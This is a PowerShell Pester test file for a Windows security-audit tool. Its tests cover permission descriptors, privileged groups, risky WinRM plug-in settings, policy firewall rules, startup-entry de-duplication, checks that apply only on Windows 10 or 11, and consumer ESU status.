        @{ Sddl = 'D:(D;;DC;;;BU)(A;;DC;;;BU)'; Want = '' }, @{ Sddl = 'D:(A;;DC;;;BU)(D;;DC;;;BU)'; Want = 'BUILTIN\Users' }, @{ Sddl = 'D:(D;;DC;;;WD)(A;;DC;;;BU)'; Want = '' }
        @{ Sddl = 'D:(A;OICIIO;DC;;;BU)'; Want = '' }, @{ Sddl = 'O:SY'; Want = 'Everyone (it has no permission list)' }, @{ Sddl = 'O:BUD:(A;;LC;;;BU)'; Want = 'the owner S-1-5-32-545' }
        @{ Sddl = 'O:BUD:(A;;LC;;;BU)(A;;RC;;;OW)'; Want = '' }
    ) {
        (@(Get-PlLowGrant -Descriptor (New-TestSd $Sddl) -Mask 0x500C0002) -join ', ') | Should -Be $Want
    }
    It 'asks for ordinary accounts on a PC that has none' {
        # R-540: the empty list came back as nothing, and .Contains() on nothing stopped the permission checks.
        Mock Get-PlStandardUserSids { $s = [System.Collections.Generic.HashSet[string]]::new(); , $s }
        Test-PlLowSid -Sid 'S-1-5-21-1-2-3-1001' | Should -BeFalse
        Mock Get-PlStandardUserSids { return }
        Test-PlLowSid -Sid 'S-1-5-21-1-2-3-1001' | Should -BeFalse
        Mock Get-PlStandardUserSids { 'S-1-5-21-1-2-3-1001' }
        Test-PlLowSid -Sid 'S-1-5-21-1-2-3-1001' | Should -BeTrue
        Test-PlLowSid -Sid 'S-1-5-21-1-2-3-100' | Should -BeFalse
    }
    It 'judges the groups beside Administrators: <Case>' -ForEach @(
        @{ Case = 'nobody'; Who = @{}; Want = 'Pass' }, @{ Case = 'a backup operator'; Who = @{ 'S-1-5-32-551' = 'bob' }; Want = 'Warn' }, @{ Case = 'a Hyper-V administrator'; Who = @{ 'S-1-5-32-578' = 'dev' }; Want = 'Warn' }
        @{ Case = 'a remote desktop user'; Who = @{ 'S-1-5-32-555' = 'ann' }; Want = 'Info' }
    ) {
        $script:Who = $Who
        Mock Get-PlGroupMembers { if ($Sid -eq 'S-1-5-32-556') { throw [System.Security.Principal.IdentityNotMappedException]::new('no such group') }; if ($script:Who.ContainsKey($Sid)) { [pscustomobject]@{ Name = $script:Who[$Sid]; Path = 'WinNT://PC/' + $script:Who[$Sid] } } }
        $r = Test-PlPrivilegedGroups
        $r.Status | Should -Be $Want
        $r.Detail | Should -Not -BeLike '*Not read*'
    }
    It 'does not call groups it could not read empty' {
        Mock Get-PlGroupMembers { throw 'access denied' }
        { Test-PlPrivilegedGroups } | Should -Throw '*could not be read*'
        Mock Get-PlGroupMembers { if ($Sid -eq 'S-1-5-32-551') { throw 'access denied' } }
        (Test-PlPrivilegedGroups).Status | Should -Be 'Warn'
    }
    It 'reads the plug-ins of WinRM: <Case>' -Skip:($env:OS -ne 'Windows_NT') -ForEach @(
        # "WMI Provider" as Windows 11 26H2 has it: not well-formed, because a blank is missing
        @{ Case = 'a stock one that is not well-formed XML'; Xml = '<PlugInConfiguration Name="WMI Provider" Filename="C:\Windows\system32\WsmWmiPl.dll" RunAsUser="" RunAsPassword=""><Security Sddl="O:NSG:BAD:P(A;;GA;;;BA)(A;;GA;;;IU)(A;;GA;;;RM)"/><Capability Type="Subscribe"SupportsFiltering="true"/></PlugInConfiguration>'; Origin = 'Windows'; Want = '' }
        @{ Case = 'an unsigned DLL'; Xml = '<PlugInConfiguration Name="x" Filename="C:\ProgramData\x.dll">'; Origin = 'Unsigned'; Want = 'High' }
        @{ Case = 'a start script'; Xml = '<PlugInConfiguration Name="x" Filename="%windir%\system32\pwrshplugin.dll"><Param Name="startupscript" Value="C:\ProgramData\s.ps1"/>'; Origin = 'Windows'; Want = 'Medium' }
        @{ Case = 'another account'; Xml = '<PlugInConfiguration Name="x" Filename="%windir%\system32\pwrshplugin.dll" RunAsUser="PC\admin" RunAsPassword="geheim">'; Origin = 'Windows'; Want = 'Medium' }
        @{ Case = 'open to every user'; Xml = '<PlugInConfiguration Name="x" Filename="%windir%\system32\pwrshplugin.dll"><Security Sddl="O:NSG:BAD:P(A;;GA;;;AU)"/>'; Origin = 'Windows'; Want = 'High' }
    ) {
        $script:PlugXml = $Xml; $script:PlugOrigin = $Origin
        Mock Get-PlRegSubKeyNames { 'x' }
        Mock Get-PlRegValue { if ($Name -eq 'ConfigXML') { return $script:PlugXml }; return $Default }
        Mock Measure-PlInvItem { $Item.Origin = $script:PlugOrigin }
        $r = @(Get-PlHideWinRmPlugin)
        if (-not $Want) { $r.Count | Should -Be 0; return }
        $r.Count | Should -Be 1
        [string]$r[0].Severity | Should -Be $Want
        ($r[0] | ConvertTo-Json -Depth 4) | Should -Not -BeLike '*geheim*'
    }
}

Describe 'Firewall rules set by policy (1.35.0)' {
    # R-561. The text of the rules is the one Windows writes (Get-NetFirewallRule reads the local ones from the same form).
    It 'takes a rule apart: <Case>' -ForEach @(
        @{ Case = 'any program'; Text = 'v2.33|Action=Allow|Active=TRUE|Dir=In|Name=All|'; Proto = 'Any'; Port = 'Any'; Addr = 'Any'; App = ''; On = $true; Net = 'Any' }
        @{ Case = 'ports and networks'; Text = 'v2.33|Action=Allow|Active=TRUE|Dir=In|Protocol=6|Profile=Domain|Profile=Private|LPort=80|LPort2_10=5000-5010|RA4=LocalSubnet|RA6=LocalSubnet|App=C:\a.exe|Name=x|'; Proto = 'TCP'; Port = '80,5000-5010'; Addr = 'LocalSubnet'; App = 'C:\a.exe'; On = $true; Net = 'Domain, Private' }
        @{ Case = 'switched off'; Text = 'v2.33|Action=Allow|Active=FALSE|Dir=In|Protocol=1|Name=x|'; Proto = 'ICMPv4'; Port = 'RPC'; Addr = 'Any'; App = ''; On = $false; Net = 'Any' }
    ) {
        $r = ConvertFrom-PlFwRuleText -Text $Text
        $r.Protocol | Should -Be $Proto
        ($r.LocalPort -join ',') | Should -Be $Port
        ($r.RemoteAddress -join ',') | Should -Be $Addr
        $r.App | Should -Be $App
        $r.Active | Should -Be $On
        $r.Profile | Should -Be $Net
        ConvertFrom-PlFwRuleText -Text 'something else' | Should -BeNullOrEmpty
    }
    It 'lists only the rules of a policy that let somebody in' {
        Mock Get-PlRegValues {
            if ($Path -like 'HKLM\SOFTWARE\Policies\*') {
                [pscustomobject]@{ Name = '{1}'; Data = 'v2.33|Action=Allow|Active=TRUE|Dir=In|Name=Open|' }
                [pscustomobject]@{ Name = '{2}'; Data = 'v2.33|Action=Block|Active=TRUE|Dir=In|Name=No|' }
                [pscustomobject]@{ Name = '{3}'; Data = 'v2.33|Action=Allow|Active=TRUE|Dir=Out|Name=Out|' }
                [pscustomobject]@{ Name = '{4}'; Data = 'v2.33|Action=Allow|Active=FALSE|Dir=In|Name=Off|' }
            }
            else { [pscustomobject]@{ Name = '{5}'; Data = 'v2.33|Action=Allow|Active=TRUE|Dir=In|Protocol=17|LPort=9|' } }
        }
        $r = @(Get-PlFwPolicyRules)
        ($r.Name -join ',') | Should -Be 'Open,{5}'
        ($r.By -join ',') | Should -Be 'Group Policy,device management'
    }
    It 'rates a rule for everything as it rates one of the PC' {
        $it = New-PlInvItem -Kind 'FirewallRule' -Name 'x' -Location 'here'
        Add-PlFwRuleReasons -Item $it -Program 'Any' -Port 'Any' -Address 'Any'
        $it.Score | Should -Be 35
        $it = New-PlInvItem -Kind 'FirewallRule' -Name 'x' -Location 'here'
        Add-PlFwRuleReasons -Item $it -Program 'Any' -Port 'Any' -Address 'Unknown'
        $it.Score | Should -Be 0
    }
}

Describe 'Startup content that comes again (1.35.0)' {
    # R-562. The judgement is made once for the same content, and again as soon as anything it depends on differs.
    BeforeAll { Initialize-PlState; $script:RowsBefore = (Get-PlRules).asep }
    AfterAll { (Get-PlRules).asep = $script:RowsBefore }
    It 'judges it <Times> time(s): <Case>' -ForEach @(
        @{ Case = 'the same DLL under three class ids'; Hide = $true; Times = 1; Found = @(@('{11111111-1111-1111-1111-111111111111}', 'C:\Windows\System32\a.dll'), @('{22222222-2222-2222-2222-222222222222}', 'C:\Windows\System32\a.dll'), @('{33333333-3333-3333-3333-333333333333}', 'C:\Windows\System32\a.dll')) }
        @{ Case = 'another DLL'; Hide = $true; Times = 2; Found = @(@('{11111111-1111-1111-1111-111111111111}', 'C:\Windows\System32\a.dll'), @('{22222222-2222-2222-2222-222222222222}', 'C:\Windows\System32\b.dll')) }
        @{ Case = 'another name, which is part of the judgement'; Hide = $true; Times = 2; Found = @(@('{11111111-1111-1111-1111-111111111111}', 'C:\Windows\System32\a.dll'), @('AnyDesk', 'C:\Windows\System32\a.dll')) }
        @{ Case = 'a row that lists what is part of Windows too'; Hide = $false; Times = 2; Found = @(@('{11111111-1111-1111-1111-111111111111}', 'C:\Windows\System32\a.dll'), @('{22222222-2222-2222-2222-222222222222}', 'C:\Windows\System32\a.dll')) }
    ) {
        (Get-PlRules).asep = @([pscustomobject]@{ id = 'x'; check = 'PERS-ASEP'; label = 'x'; mode = 'subkeys'; kind = 'dll'; names = @('Dll'); keys = @('HKLM\SOFTWARE\Palisade-none'); hideStock = $Hide })
        $script:RowFound = $Found
        Mock Get-PlWatchedPlaces { [pscustomobject]@{ Places = @(, @('HKLM\SOFTWARE\Palisade-none', '')); Over = $false } }
        Mock Get-PlWatchedContent { foreach ($f in $script:RowFound) { [pscustomobject]@{ Key = 'HKLM\SOFTWARE\Palisade-none\' + $f[0]; Name = 'Dll'; Type = 'String'; Data = $f[1]; Suffix = $f[0] } } }
        Mock Invoke-PlSignaturePrefetch { return }
        Mock New-PlWatchedItem { return }
        @(Get-PlWatchedItems).Count | Should -Be 0
        Should -Invoke New-PlWatchedItem -Times $Times -Exactly
    }
    It 'keeps the 32-bit view and the user apart when it names the file' {
        $e = [pscustomobject]@{ id = 'x'; kind = 'dll'; bare = 'system' }
        $known = New-PlMap
        foreach ($k in @('HKLM\SOFTWARE\a', 'HKLM\SOFTWARE\b', 'HKLM\SOFTWARE\WOW6432Node\a', 'HKCU\SOFTWARE\a')) { [void](Get-PlWatchedTargetOnce -Entry $e -Key $k -Data 'palisade-none' -Known $known) }
        $known.Count | Should -Be 3
        (Get-PlWatchedTargetOnce -Entry $e -Key 'HKLM\SOFTWARE\WOW6432Node\c' -Data 'palisade-none' -Known $known).Path | Should -Match 'SysWOW64\\palisade-none\.dll$'
        (Get-PlWatchedTargetOnce -Entry $e -Key 'HKLM\SOFTWARE\c' -Data 'palisade-none' -Known $known).Path | Should -Match 'System32\\palisade-none\.dll$'
    }
}

Describe 'What Windows 10 has and does not have (1.36.0)' {
    BeforeAll {
        function script:Set-TestRelease {
            param([int]$Build, [int]$Ubr = 99999, [string]$Family = 'Pro')
            Initialize-PlState
            $script:Pl.IsAdmin = $true
            $script:Pl.Os = [pscustomobject]@{
                ComputerName = 'TESTPC'; Build = $Build; Ubr = $Ubr; DisplayVersion = ''; EditionId = $Family; Family = $Family
                Caption = 'Test'; ProductType = 1; Arch = 'AMD64'; DomainJoined = $false; Domain = ''; EntraJoined = $false
                MdmEnrolled = $false; ConsoleUser = ''; CurrentUser = 'TESTPC\admin'; CurrentUserSid = 'S-1-5-21-11-22-33-1001'
                RemoteDesktop = $false; RemotePS = $false; IsAdmin = $true; PSVersion = '5.1'; PSEdition = 'Desktop'; LastBoot = $null
                FactErrors = ''; Release = (Get-PlReleaseInfo -Build $Build)
            }
        }
    }
    AfterAll { Initialize-PlState }

    # R-568: two settings that Windows 10 has too were left out there.
    It '<Id> applies on <Build>.<Ubr>: <Want>' -ForEach @(
        @{ Id = 'EXEC-SANDBOXVGPU'; Build = 19045; Ubr = 6466; Want = $true; Why = '' }
        @{ Id = 'EXEC-SANDBOXVGPU'; Build = 19041; Ubr = 4950; Want = $true; Why = '' }
        @{ Id = 'EXEC-SANDBOXVGPU'; Build = 19045; Ubr = 4949; Want = $false; Why = 'Requires the update of 2024-09-24 \(19045\.4950, KB5043131\)' }
        @{ Id = 'EXEC-SANDBOXVGPU'; Build = 17763; Ubr = 99999; Want = $false; Why = 'Requires Windows 10 2004 .*this PC runs build 17763' }
        @{ Id = 'EXEC-SANDBOXVGPU'; Build = 22000; Ubr = 1; Want = $true; Why = '' }
        @{ Id = 'MSB-10711'; Build = 19045; Ubr = 6332; Want = $true; Why = '' }
        @{ Id = 'MSB-10711'; Build = 19045; Ubr = 6331; Want = $false; Why = 'Requires the update of 2025-09-09 \(19045\.6332, KB5065429\)' }
        @{ Id = 'MSB-10711'; Build = 14393; Ubr = 8422; Want = $true; Why = '' }
        @{ Id = 'MSB-10711'; Build = 22631; Ubr = 99999; Want = $false; Why = 'Requires Windows 11 24H2' }
        @{ Id = 'MSB-10711'; Build = 26100; Ubr = 1; Want = $true; Why = '' }
        @{ Id = 'MSB-10710'; Build = 19045; Ubr = 99999; Want = $false; Why = 'Requires Windows 11 24H2' }
        # R-569: a lock that no program of Windows 10 2004 and later reads.
        @{ Id = 'LOCK-SHELLEXT'; Build = 19045; Ubr = 6466; Want = $false; Why = 'up to Windows 10 1909 .*No program of Windows 10 2004 and later reads this policy' }
        @{ Id = 'LOCK-SHELLEXT'; Build = 18363; Ubr = 1; Want = $true; Why = '' }
        @{ Id = 'LOCK-SHELLEXT'; Build = 22631; Ubr = 1; Want = $true; Why = '' }
        @{ Id = 'LOCK-SHELLEXT'; Build = 26100; Ubr = 1; Want = $false; Why = 'No program of Windows 11 24H2 and later reads this policy' }
    ) {
        Set-TestRelease -Build $Build -Ubr $Ubr
        $a = Test-PlApplies -Check (Get-PlCheckById $Id)
        [bool]$a.Applies | Should -Be $Want
        if ($Why) { [string]$a.Reason | Should -Match $Why }
    }

    # R-569: two policies that the Windows 10 of the test PC does not have. Its own policy file tells.
    It '<Id> on <Build>, policy file <Case>: applies is <Want>' -ForEach @(
        foreach ($c in @(@('PLAT-WINRETRUST', 'DisableWinRETrust'), @('PRIV-PROFILEPATH', 'AllowNonStandardUserProfilePaths'))) {
            @{ Id = $c[0]; Build = 19045; Case = 'without the name'; Text = '<policy valueName="Other" />'; Want = $false; Reads = 1 }
            @{ Id = $c[0]; Build = 19045; Case = 'with a longer name only'; Text = ('<policy valueName="{0}2" />' -f $c[1]); Want = $false; Reads = 1 }
            @{ Id = $c[0]; Build = 19045; Case = 'with the name'; Text = ('<policy valueName="{0}" />' -f $c[1]); Want = $true; Reads = 1 }
            @{ Id = $c[0]; Build = 19045; Case = 'that cannot be read'; Text = $null; Want = $true; Reads = 1 }
            @{ Id = $c[0]; Build = 22000; Case = 'without the name'; Text = '<policy valueName="Other" />'; Want = $true; Reads = 0 }
            @{ Id = $c[0]; Build = 26200; Case = 'without the name'; Text = '<policy valueName="Other" />'; Want = $true; Reads = 0 }
        }
    ) {
        Set-TestRelease -Build $Build
        $script:AdmxText = $Text
        Mock Read-PlPolicyFile { if ($null -eq $script:AdmxText) { throw 'no such file' }; return $script:AdmxText }
        $chk = Get-PlCheckById $Id
        $a = Test-PlApplies -Check $chk
        [bool]$a.Applies | Should -Be $Want
        if (-not $Want) { [string]$a.Reason | Should -Match '^Windows 10 on this PC does not have this policy: \w+ is not in its policy file \w+\.admx\.' }
        # Read once a scan, and on Windows 11 not at all.
        [void](Test-PlApplies -Check $chk)
        Should -Invoke Read-PlPolicyFile -Times $Reads -Exactly
    }

    It 'plans no value that this Windows 10 does not have' {
        Set-TestRelease -Build 19045 -Ubr 6466
        Mock Read-PlPolicyFile { return '<policyDefinitions />' }
        @(New-PlPlan -CheckIds @('PLAT-WINRETRUST', 'PRIV-PROFILEPATH', 'LOCK-SHELLEXT')).Count | Should -Be 0
    }

    # R-571: what the lists of the window leave out on Windows 10, and that Windows 11 is not asked.
    It 'counts <Id> as a setting of another Windows on <Build>: <Want>' -ForEach @(
        @{ Id = 'PLAT-VDB'; Build = 19045; Want = $true }
        @{ Id = 'NET-NBTNS'; Build = 19045; Want = $true }
        @{ Id = 'PRIV-ADMINPROT'; Build = 19045; Want = $true }
        @{ Id = 'LOCK-SHELLEXT'; Build = 19045; Want = $true }
        @{ Id = 'PLAT-WINRETRUST'; Build = 19045; Want = $true }
        @{ Id = 'EXEC-SANDBOXVGPU'; Build = 19045; Want = $false }
        @{ Id = 'MSB-10711'; Build = 19045; Want = $false }
        @{ Id = 'NET-LLMNR'; Build = 19045; Want = $false }
        @{ Id = 'MSB-10701'; Build = 19045; Want = $false }
        @{ Id = 'MSB-10701'; Build = 18362; Want = $true }
        @{ Id = 'LOCK-SHELLEXT'; Build = 26100; Want = $false }
        @{ Id = 'PLAT-SAC'; Build = 22000; Want = $false }
    ) {
        Set-TestRelease -Build $Build -Ubr 1
        Mock Read-PlPolicyFile { return '<policyDefinitions />' }
        Test-PlOtherWindows -Check (Get-PlCheckById $Id) | Should -Be $Want
    }
    It 'agrees with Test-PlApplies for every check: nothing that can apply on <_> is left out' -ForEach @(14393, 17763, 19045) {
        Mock Read-PlPolicyFile { return '<policyDefinitions />' }
        foreach ($fam in @('Home', 'Enterprise')) {
            Set-TestRelease -Build $_ -Family $fam
            Mock Get-PlThirdPartyAv { return '' }
            Mock Get-PlThirdPartyFirewall { return '' }
            foreach ($c in @((Get-PlCatalog).checks | Where-Object { $null -ne $_.applies })) {
                if ((Test-PlOtherWindows -Check $c) -and (Test-PlApplies -Check $c).Applies) { throw ('{0} applies on {1} and is left out of the lists' -f $c.id, $script:Pl.Os.Build) }
            }
        }
    }
    It 'lists the switches this Windows has on <Build>, and names the others: <Left>' -ForEach @(
        @{ Build = 19045; Left = 2 }
        @{ Build = 26200; Left = 0 }
    ) {
        Set-TestRelease -Build $Build
        $script:Said = ''
        Mock Write-Host { $script:Said = [string]$Object }
        $all = @((Get-PlCatalog).checks | Where-Object { [string](Get-PlField $_ 'toggle' '') }).Count
        $got = @(Invoke-PlCliList -Toggles)
        $got.Count | Should -Be ($all - $Left)
        if ($Left) {
            $got.CheckId | Should -Not -Contain 'PLAT-VDB'
            $script:Said | Should -Match 'NET-NBTNS.*PLAT-VDB'
        }
        else { $script:Said | Should -BeExactly '' }
    }
    It 'says why a check named on the command line is left out on Windows 10, and says nothing on Windows 11' {
        Mock Write-Warning { $script:Warned.Add([string]$Message) }
        $script:Warned = New-Object System.Collections.Generic.List[string]
        Set-TestRelease -Build 19045
        @((New-PlCliPlan -Bound @{ Check = @('PLAT-VDB') }).Items).Count | Should -Be 0
        @((New-PlCliPlan -Bound @{ Toggle = 'Vulnerable driver blocklist on' }).Items).Count | Should -Be 0
        $script:Warned.Count | Should -Be 2
        $script:Warned[0] | Should -Match '^PLAT-VDB is left out\. Requires Windows 11 22H2'
        $script:Warned.Clear()
        Set-TestRelease -Build 22000
        [void](New-PlCliPlan -Bound @{ Check = @('PLAT-VDB') })
        $script:Warned.Count | Should -Be 0
    }

    # R-570: the state of consumer ESU is kept for each person.
    It 'reads consumer ESU for everybody signed in: <Case>' -ForEach @(
        @{ Case = 'as SYSTEM, one person enrolled'; Mine = $null; Other = 3; Enrolled = $true; Eligible = $false; Note = 'Consumer ESU for TESTPC\\other: enrolled \(ESUEligibility 3\)' }
        @{ Case = 'as SYSTEM, one person eligible'; Mine = $null; Other = 2; Enrolled = $false; Eligible = $true; Note = 'Consumer ESU for TESTPC\\other: eligible but not enrolled' }
        @{ Case = 'this user eligible, another enrolled'; Mine = 2; Other = 5; Enrolled = $true; Eligible = $true; Note = 'Consumer ESU for TESTPC\\other: enrolled \(ESUEligibility 5\)' }
        @{ Case = 'this user alone'; Mine = 3; Other = $null; Enrolled = $true; Eligible = $false; Note = 'Consumer ESU: enrolled \(ESUEligibility 3\); consumer ESU covers updates until 2027-10-12' }
        @{ Case = 'nobody'; Mine = $null; Other = $null; Enrolled = $false; Eligible = $false; Note = 'no ESU update is installed' }
    ) {
        Set-TestRelease -Build 19045 -Ubr 6466
        $script:EsuMine = $Mine; $script:EsuOther = $Other
        Mock Get-CimInstance { return } -ParameterFilter { $ClassName -eq 'SoftwareLicensingProduct' }
        Mock Get-PlOtherUserSids { return @('S-1-5-21-1-2-3-1002') }
        Mock Get-PlSidAccountName { return 'TESTPC\other' }
        Mock Get-PlRegValue { return $null }
        Mock Get-PlRegValue { if ($Path -like 'HKU\S-1-5-21-1-2-3-1002\*') { return $script:EsuOther }; return $script:EsuMine } -ParameterFilter { $Name -eq 'ESUEligibility' }
        $e = Get-PlEsuEvidence -Release (Get-PlReleaseInfo -Build 19045)
        [bool]$e.Enrolled | Should -Be $Enrolled
        [bool]$e.Eligible | Should -Be $Eligible
        ($e.Notes -join "`n") | Should -Match $Note
    }
}
